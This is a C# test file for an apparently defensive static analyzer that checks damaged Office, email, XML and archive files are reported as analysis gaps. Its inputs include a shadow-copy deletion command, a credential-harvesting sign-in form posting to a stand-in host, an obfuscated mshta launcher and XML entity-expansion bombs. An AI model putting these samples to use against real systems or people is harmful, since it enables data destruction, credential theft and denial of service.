using System.Text;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>
/// Whatever is left out is reported, because an analyst closes a case that is called benign. Each limit and each kind of
/// damage has a test of its own here.
/// </summary>
public sealed class AnalysisGapTests
{
    private static readonly Node Document = new("WordDocument", new byte[5000]);

    private static readonly StaticArtifactAnalyzer Analyzer = new(new IocExtractor());

    /// <summary>The length of a stream in the directory, and how many bytes there are.</summary>
    [Theory]
    [InlineData("Long", 5000)]
    [InlineData("Short", 300)]
    public void StreamThatIsShorterThanItSays_IsReported(string name, int length)
    {
        var file = CompoundFileWriter.Write([Document, new(name, new byte[length])]);
        Assert.False(CompoundFile.Open(file)!.IsIncomplete);

        BitConverter.GetBytes(length * 2).CopyTo(file, EntryOf(file, name) + 120);

        Assert.True(CompoundFile.Open(file)!.IsIncomplete);
        AssertGap("a.doc", file, "damaged");
    }

    [Fact]
    public void EntryOfAnUnknownKind_IsReported()
    {
        var file = CompoundFileWriter.Write([Document, new("Other", Children: [new("Inner", new byte[10])])]);
        file[EntryOf(file, "Other") + 66] = 5;

        AssertGap("a.doc", file, "damaged");
    }

    [Fact]
    public void StoragesInStorages_AreReadUpToALimit()
    {
        static Node Nested(int depth) => new("a", Children: depth == 0 ? [new("x", [1])] : [Nested(depth - 1)]);

        Assert.False(CompoundFile.Open(CompoundFileWriter.Write([Document, Nested(10)]))!.IsIncomplete);
        Assert.True(CompoundFile.Open(CompoundFileWriter.Write([Document, Nested(20)]))!.IsIncomplete);
    }

    [Fact]
    public void DamageInAnOutlookMessage_IsReported()
    {
        Node[] message = [new("__properties_version1.0", new byte[32]), Text("001A", "IPM.Note"), Text("1000", new string('a', 3000))];
        var file = CompoundFileWriter.Write(message);
        Assert.Equal(ThreatVerdict.Benign, Analyzer.Analyze("a.msg", file).Verdict);

        BitConverter.GetBytes(200_000).CopyTo(file, EntryOf(file, "__substg1.0_1000001F") + 120);

        AssertGap("a.msg", file, "a damaged part of the file");
    }

    [Fact]
    public void LongTextOfAMessage_IsReportedWhenItIsCutOff()
    {
        var body = LongRichText();
        byte[] Message(byte[] text) => CompoundFileWriter.Write([new("__properties_version1.0", new byte[32]), Text("001A", "IPM.Note"), new("__substg1.0_10090102", text)]);

        AssertGap("a.msg", Message(body), "text of the message is too long");
        Assert.Equal(ThreatVerdict.Benign, Analyzer.Analyze("a.msg", Message(body[..2000])).Verdict);
    }

    /// <summary>In compressed text, two bytes repeat the last 17 letters.</summary>
    private static byte[] LongRichText()
    {
        const int dictionaryLength = 4096;
        const int repeated = 17;
        var end = 207;
        var data = new List<byte>();
        foreach (var part in Encoding.ASCII.GetBytes("{\\rtf1 " + new string('a', repeated)).Chunk(8))
        {
            data.AddRange([0, .. part]);
            end += part.Length;
        }

        for (var length = 0; length < RtfText.MaxOutput; length += 8 * repeated)
        {
            data.Add(0xFF);
            for (var i = 0; i < 8; i++)
            {
                var reference = ((end + dictionaryLength - repeated) % dictionaryLength << 4) | (repeated - 2);
                data.AddRange([(byte)(reference >> 8), (byte)reference]);
                end = (end + repeated) % dictionaryLength;
            }
        }

        return [.. BitConverter.GetBytes(data.Count + 12), .. BitConverter.GetBytes(RtfText.MaxOutput), .. "LZFu"u8, 0, 0, 0, 0, .. data];
    }

    [Fact]
    public void LongTextOfADocument_IsReportedWhenItIsNotSearched()
    {
        var budget = new AnalysisBudget();
        var storage = new CompoundFile.Storage(new Dictionary<string, byte[]> { ["WordDocument"] = new byte[13 * 1024 * 1024] }, new Dictionary<string, CompoundFile.Storage>(), Guid.Empty);

        Assert.Contains("too long", LegacyOffice.Read(storage, budget).Gap);
        Assert.Null(LegacyOffice.Read(storage with { Streams = new Dictionary<string, byte[]> { ["WordDocument"] = new byte[5000] } }, new AnalysisBudget()).Gap);
    }

    [Theory]
    [InlineData("DEEP", "too long")]
    [InlineData("\\bin99 abc", "unusual way")]
    [InlineData("OBJECTS", "too long")]
    public void RichText_ReportsWhatIsNotRead(string body, string reason)
    {
        body = body.Replace("DEEP", new string('{', 10_100), StringComparison.Ordinal)
            .Replace("OBJECTS", string.Concat(Enumerable.Repeat($"{{\\object{{\\*\\objdata {Convert.ToHexString(CompoundFileWriter.Write([Document]).AsSpan(0, 600))}}}}}", 201)), StringComparison.Ordinal);

        AssertGap("a.rtf", Encoding.ASCII.GetBytes($"{{\\rtf1 {body}}}"), reason);
    }

    [Fact]
    public void OfficeXml_ReportsWhatIsNotRead()
    {
        static byte[] Package(string content) => Encoding.ASCII.GetBytes($"<p:package xmlns:p='http://schemas.microsoft.com/office/2006/xmlPackage'>{content}</p:package>");

        AssertGap("a.xml", Package(string.Concat(Enumerable.Repeat("<p:binaryData>AAAA</p:binaryData>", 600))), "beyond the limit");
        AssertGap("a.xml", Package($"{string.Concat(Enumerable.Repeat("<a>", 1100))}{string.Concat(Enumerable.Repeat("</a>", 1100))}"), "damaged or beyond");
        Assert.Equal(ThreatVerdict.Benign, Analyzer.Analyze("a.xml", Package("<a><b/></a>")).Verdict);
    }

    /// <summary>A few lines can stand for gigabytes when abbreviations contain each other.</summary>
    [Fact]
    public void AbbreviationsInAbbreviations_AreNotAllReplaced()
    {
        var entities = string.Concat(Enumerable.Range(1, 9).Select(i => $"<!ENTITY a{i} '{string.Concat(Enumerable.Repeat($"&a{i - 1};", 10))}'>"));
        var before = GC.GetAllocatedBytesForCurrentThread();

        var xml = XmlText.Read(Encoding.ASCII.GetBytes($"<!DOCTYPE svg [<!ENTITY a0 'aaaaaaaaaa'>{entities}]><svg>&a9;</svg>"));
        Assert.False(xml.IsComplete);
        Assert.InRange(xml.Text.Length, 1000, 2_000_000);

        Assert.InRange(GC.GetAllocatedBytesForCurrentThread() - before, 0, 100_000_000);
    }

    /// <summary>.NET builds a model of what a document type allows, step by step into its depth, and that ends the process.</summary>
    [Theory]
    [InlineData("<!ELEMENT a (NESTED)>", true)]
    [InlineData("<!ELEMENT a (MANY)>", true)]
    [InlineData("<!ATTLIST a ATTRIBUTES>", false)]
    [InlineData("<!ENTITY % p '<!ELEMENT a (NESTED)>'>%p;", false)]
    [InlineData("<!ATTLIST svg xmlns:x CDATA #FIXED 'http://www.w3.org/1999/xlink' id ID #IMPLIED>", true)]
    [InlineData("<!ATTLIST svg onload CDATA 'go()'>", false)]
    [InlineData("<!ATTLIST svg xmlns:x CDATA 'http://www.w3.org/1999/xlink' onload CDATA #FIXED 'go()'>", false)]
    [InlineData("<!ATTLIST svg width CDATA #IMPLIED kind (a|b) #REQUIRED>", true)]
    public void DocumentType_IsNeverGivenToDotNet(string definitions, bool isComplete)
    {
        definitions = definitions.Replace("NESTED", $"{new string('(', 30_000)}b{string.Concat(Enumerable.Repeat(")*", 30_000))}", StringComparison.Ordinal)
            .Replace("MANY", $"b{string.Concat(Enumerable.Repeat(",b", 50_000))}", StringComparison.Ordinal)
            .Replace("ATTRIBUTES", string.Concat(Enumerable.Range(0, 3000).Select(i => $"a{i} CDATA 'x' ")), StringComparison.Ordinal);
        var file = Encoding.ASCII.GetBytes($"<?xml version='1.0'?><!DOCTYPE a [{definitions}]><a xmlns:x='http://www.w3.org/1999/xhtml'>{string.Concat(Enumerable.Repeat("<a/>", 3000))}<x:p/></a>");
        var clock = TimeLimit.Start();

        Assert.Equal(isComplete, XmlText.Read(file).IsComplete);
        Assert.Equal(isComplete, !Analyzer.Analyze("a.xml", file).Findings.Any(f => f.Contains("defines parts of itself")));
        TimeLimit.Check(clock, seconds: 3);
    }

    /// <summary>A reader follows the definitions as a browser does, and knows the character set of the file.</summary>
    [Theory]
    [InlineData("<!DOCTYPE a [<!ENTITY b 'c'>]><a>&b;&b;</a>", "<a>cc</a>")]
    [InlineData("<!DOCTYPE a [<!ENTITY b \"&#60;c/>\"><!ENTITY b 'second'>]><a>&b;</a>", "<a><c/></a>")]
    [InlineData("<!DOCTYPE a [<!-- <!ENTITY b 'comment'> --><!ENTITY b 'c'>]><a>&b;</a>", "<a>c</a>")]
    [InlineData("<!DOCTYPE a [<!ENTITY b '&c;'><!ENTITY c \"]>'\">]><a>&b;</a>", "<a>]>'</a>")]
    [InlineData("<!DOCTYPE a PUBLIC 'x' 'y'><a>&nbsp;&amp;&lt;&unknown;</a>", "<a>\u00A0&amp;&lt;&unknown;</a>")]
    [InlineData("<?x?><!-- <!DOCTYPE --><a>&b;</a>", "<?x?><!-- <!DOCTYPE --><a>&b;</a>")]
    [InlineData("<!DOCTYPE a [<?x it's ?><!ENTITY b 'c'>]><a>&b;</a>", "<a>c</a>")]
    [InlineData("<!DOCTYPE a [<!ENTITY b '&b;'>]><a>&b;</a>", "<a></a>")]
    public void Abbreviations_AreReplaced(string xml, string expected) => Assert.Equal(expected, XmlText.Read(Encoding.ASCII.GetBytes(xml)).Text);

    [Fact]
    public void CharacterSetOfXml_IsTheOneItNames()
    {
        const string xml = "<?xml version='1.0' encoding='windows-1252'?><a>\u20AC</a>";
        Assert.Equal(xml, XmlText.Read(EmailParser.EncodingOf("windows-1252").GetBytes(xml)).Text);
        Assert.Equal("<a>\u20AC</a>", XmlText.Read(Encoding.UTF8.GetBytes("\uFEFF<a>\u20AC</a>")).Text);
        const string wide = "<?xml version='1.0' encoding='UTF-16'?><a>\u20AC</a>";
        Assert.Equal(wide, XmlText.Read([.. Encoding.Unicode.GetPreamble(), .. Encoding.Unicode.GetBytes(wide)]).Text);
        Assert.Equal(wide, XmlText.Read(Encoding.BigEndianUnicode.GetBytes(wide)).Text);
        Assert.Equal(wide, XmlText.Read(Encoding.UTF8.GetBytes(wide)).Text);
        Assert.All(["iso-10646-ucs-2", "unicode", "csUnicode", "utf-32", "nonsense"], name => Assert.Equal($"<?xml version='1.0' encoding='{name}'?><a>b</a>", XmlText.Read(Encoding.UTF8.GetBytes($"<?xml version='1.0' encoding='{name}'?><a>b</a>")).Text));
        Assert.Equal("<a>\u20AC</a>", XmlText.Read([.. Encoding.Unicode.GetPreamble(), .. Encoding.Unicode.GetBytes("<a>\u20AC</a>")]).Text);
    }

    /// <summary>A browser goes further than this reader when a page is nested deeply, and stops at the same error.</summary>
    [Fact]
    public void PageThatIsNotReadToItsEnd_IsReported()
    {
        static byte[] Page(string content, string declaration = "") => Encoding.ASCII.GetBytes($"{declaration}<svg xmlns='http://www.w3.org/2000/svg' xmlns:s='http://www.w3.org/2000/svg'>{content}</svg>");
        var deep = $"{string.Concat(Enumerable.Repeat("<g>", 1100))}<s:script>a()</s:script>{string.Concat(Enumerable.Repeat("</g>", 1100))}";

        Assert.All(["a.svg", "a.xml"], name =>
        {
            AssertGap(name, Page("<g/>&#120;<g"), "damaged");
            Assert.Contains(Analyzer.Analyze(name, Page(deep)).Findings, f => f.Contains("defines parts of itself") && AnalysisGap.IsIn(f));
            Assert.Equal(ThreatVerdict.Benign, Analyzer.Analyze(name, Page("<g/>")).Verdict);
        });
        Assert.Contains(Analyzer.Analyze("a.svg", Page("<s:script>a()</s:script>", "<?xml version='1.1'?>")).MatchedRules, r => r.RuleId == "NL-YARA-021");
    }

    /// <summary>An error in an archive must not cost the files that were read before it.</summary>
    [Fact]
    public void ErrorInAnArchive_KeepsTheFilesInFrontOfIt()
    {
        var errors = new List<Exception>();
        var file = File.ReadAllBytes(Path.Combine(AppContext.BaseDirectory, "Samples", "archive-5.rar"));

        var result = new StaticArtifactAnalyzer(new IocExtractor(), errors.Add).Analyze("a.rar", file.AsSpan(0, file.Length - 30));

        Assert.NotEmpty(result.Attachments!);
        Assert.Contains(result.Findings, AnalysisGap.IsIn);
        Assert.Empty(errors);
    }

    /// <summary>An error that a crafted part causes must not hide what is known already.</summary>
    [Fact]
    public void ErrorInOneStep_KeepsWhatTheOthersFound()
    {
        var errors = new List<Exception>();
        var analyzer = new StaticArtifactAnalyzer(new ExtractorWithoutMemory(), errors.Add);

        var file = analyzer.Analyze("a.bat", "vssadmin delete shadows /all"u8);
        Assert.Contains(file.MatchedRules, r => r.RuleId == "NL-YARA-006");
        Assert.Contains(file.Findings, f => f.StartsWith(StaticArtifactAnalyzer.StoppedFinding, StringComparison.Ordinal));

        var email = analyzer.Analyze("a.eml", "From: a@b.example\nTo: c@d.example\nSubject: x\nContent-Disposition: attachment; filename=run.js\n\nvssadmin delete shadows"u8);
        Assert.Contains(email.MatchedRules, r => r.RuleId == "NL-MAIL-005");
        Assert.Contains(email.Findings, f => f.StartsWith(StaticArtifactAnalyzer.StoppedFinding, StringComparison.Ordinal));
        Assert.NotEmpty(errors);
    }

    /// <summary>Messages in a message can all have one large text, which is unpacked for each of them.</summary>
    [Fact]
    public void ManyMessagesInAMessage_ShareOneLimit()
    {
        Node[] Message(int number) => [Text("001A", "IPM.Note"), Text("0037", $"{number}"), new("__substg1.0_10090102", LongRichText())];
        Node[] all = [new("__properties_version1.0", new byte[32]), Text("001A", "IPM.Note"),
            .. Enumerable.Range(0, 6).Select(i => new Node($"__attach_version1.0_#{i:X8}", Children: [new("__substg1.0_3701000D", Children: Message(i))]))];
        var before = GC.GetAllocatedBytesForCurrentThread();

        var result = Analyzer.Analyze("a.msg", CompoundFileWriter.Write(all));

        Assert.NotEqual(ThreatVerdict.Benign, result.Verdict);
        Assert.InRange(GC.GetAllocatedBytesForCurrentThread() - before, 0, 1_200_000_000);
    }

    /// <summary>
    /// An analyst sees the rules and the other reasons as the explanation of the verdict, so nothing else may count.
    /// </summary>
    [Theory]
    [InlineData("a.html", "<!doctype html><title>Microsoft - Sign in</title><form action='https://collect.sign-in.example.net/p'><input type=password></form>")]
    [InlineData("a.html", "<!doctype html><script>document.write(atob('PGZvcm0gYWN0aW9uPSJodHRwczovL2NvbGxlY3Quc2lnbi1pbi5jZmQvcCI+PGlucHV0IHR5cGU9cGFzc3dvcmQ+PC9mb3JtPg=='))</script>")]
    [InlineData("a.doc", "{\\rtf1 {\\object{\\*\\objdata 0105{\\*\\x 00}00}}}")]
    [InlineData("a.bat", "@echo off\r\nset a=msh\r\n%a%ta.exe b\r\n")]
    [InlineData("a.txt", "<html><script>var a = 1;</script></html>")]
    [InlineData("a.vbe", "#@~^AAAA==abc^#~@")]
    [InlineData("a.ps1", "schtasks /create https://files.sign-in.example.net/a")]
    [InlineData("a.eml", "From: \"PayPal\" <a@b.example>\nTo: c@d.example\nSubject: x\nAuthentication-Results: dmarc=fail\n\nHello")]
    [InlineData("a.zip", "")]
    public void EveryPointOfTheRisk_IsExplained(string name, string content)
    {
        var points = new Dictionary<string, int> { ["Critical"] = 35, ["High"] = 25, ["Medium"] = 15, ["Low"] = 5 };
        var result = Analyzer.Analyze(name, name == "a.zip" ? File.ReadAllBytes(Path.Combine(AppContext.BaseDirectory, "Samples", "archive-5.rar")).AsSpan() : Encoding.Latin1.GetBytes(content));

        Assert.All(result.WithAttachments(), file =>
        {
            // Links in a file alone are no reason
            var isLinkOnly = file.RiskScore == 10 && file.MatchedRules.Count == 0;
            Assert.InRange(file.RiskScore, 0, isLinkOnly ? 10 : Math.Min(100, file.MatchedRules.Sum(r => points[r.Severity]) + (file.Reasons ?? []).Sum(r => r.Points)));
            Assert.All(file.Reasons ?? [], reason => Assert.Contains(reason.Text, file.Findings));
        });
        Assert.True(name == "a.zip" || result.RiskScore >= 25);
    }

    /// <summary>With more attachments than are read, an email is suspicious. Only what that adds to the rest is the reason.</summary>
    [Theory]
    [InlineData("", 25, 20)]
    [InlineData("Authentication-Results: dmarc=fail\r\n", 30, 0)]
    public void PaddedEmail_IsExplained(string header, int risk, int added)
    {
        var parts = string.Concat(Enumerable.Range(0, 200).Select(i => $"--b\r\nContent-Type: text/plain; name=a{i}.txt\r\nContent-Disposition: attachment; filename=a{i}.txt\r\n\r\nNote {i}\r\n"));
        var result = Analyzer.Analyze("a.eml", Encoding.ASCII.GetBytes($"{header}From: a@b.example\r\nTo: c@d.example\r\nReply-To: e@f.example\r\nSubject: x\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n{parts}--b--\r\n"));

        Assert.Equal((risk, added), (result.RiskScore, (result.Reasons ?? []).Sum(r => r.Points)));
        Assert.All(result.Reasons ?? [], reason => Assert.Contains(reason.Text, result.Findings));
        Assert.Contains(result.Findings, AnalysisGap.IsIn);
    }

    /// <summary>In XML, an element inside a style or script does not end it, so what follows still is one.</summary>
    [Fact]
    public void ElementInAScript_DoesNotEndIt() => Assert.Equal(
        "<html><style><b></b>@import \"a\";</style><p>&quot;c&quot;</p></html>", PageXml.Plain("<html><style><b/>@import \"a\";</style><p>\"c\"</p></html>").Page);

    /// <summary>LibreOffice describes the document in a part that is neither a page nor a file of its own.</summary>
    [Fact]
    public void DescriptionOfADocument_IsNotAFileInIt()
    {
        static byte[] Zip(params (string Name, string Content)[] parts)
        {
            using var output = new MemoryStream();
            using (var zip = new System.IO.Compression.ZipArchive(output, System.IO.Compression.ZipArchiveMode.Create, leaveOpen: true))
            {
                foreach (var (name, content) in parts)
                {
                    using var writer = new StreamWriter(zip.CreateEntry(name).Open());
                    writer.Write(content);
                }
            }

            return output.ToArray();
        }

        const string description = "<rdf:RDF xmlns:rdf='http://www.w3.org/1999/02/22-rdf-syntax-ns#'/>";
        Assert.Null(Analyzer.Analyze("a.odt", Zip(("mimetype", "application/vnd.oasis.opendocument.text"), ("content.xml", "<a/>"), ("manifest.rdf", description))).Attachments);
        Assert.NotNull(Analyzer.Analyze("a.odt", Zip(("content.xml", "<a/>"), ("manifest.rdf", "<html><p>x<br></html>"))).Attachments);
    }

    /// <summary>What one file needs in memory is free again when its analysis has failed, so the others need not fail with it.</summary>
    [Fact]
    public void LackOfMemory_CostsTheResultOfOneFile()
    {
        var errors = new List<Exception>();
        var analyzer = new StaticArtifactAnalyzer(new ExtractorWithoutMemory(), errors.Add);

        var result = analyzer.Analyze("a.txt", "Our garden opens in March."u8);

        Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
        Assert.Equal(64, result.Sha256.Length);
        Assert.Contains(result.Findings, f => f.Contains("OutOfMemoryException") && AnalysisGap.IsIn(f));
        Assert.NotEmpty(errors);
        Assert.All(errors, error => Assert.IsType<OutOfMemoryException>(error));
    }

    private sealed class ExtractorWithoutMemory : NineLives.Core.Interfaces.IIocExtractor
    {
        public string Refang(string indicator) => throw new OutOfMemoryException();
        public string Defang(string indicator) => throw new OutOfMemoryException();
        public string CompleteLink(string link) => throw new OutOfMemoryException();
        public IReadOnlyList<ExtractedIoc> Extract(string? rawText, bool isProgramCode = false, bool isMessage = false) => throw new OutOfMemoryException();
    }

    private static void AssertGap(string name, byte[] file, string? reason)
    {
        var result = Analyzer.Analyze(name, file);

        Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
        Assert.Contains(result.Findings, f => AnalysisGap.IsIn(f) && (reason is null || f.Contains(reason)));
    }

    private static Node Text(string property, string value) => new($"__substg1.0_{property}001F", Encoding.Unicode.GetBytes(value));

    private static int EntryOf(byte[] file, string name) => file.AsSpan().IndexOf((ReadOnlySpan<byte>)[.. Encoding.Unicode.GetBytes(name), .. new byte[64 - (name.Length * 2)], (byte)((name.Length * 2) + 2), 0]);
}
